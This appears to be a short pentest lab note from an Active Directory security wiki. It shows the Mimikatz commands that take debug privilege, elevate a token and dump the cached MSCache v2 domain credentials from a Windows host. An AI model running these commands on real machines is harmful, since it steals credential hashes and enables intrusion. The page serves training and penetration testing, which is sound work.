---
description: >-
  Active Directory security notes for Extracting the credential cache with
  Mimikatz, covering enumeration, Kerberos, credentials, ACL abuse, lateral
  movement, exploitation workflow, and validation steps
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Extracting the credential cache with Mimikatz

In the lab, we run:

```bash
./mimikatz.exe

privilege::debug
token::elevate

lsadump::cache
```

This command displays the MSCache v2 entries present on the machine.

<figure><img src="../../.gitbook/assets/image (3306).png" alt=""><figcaption></figcaption></figure>
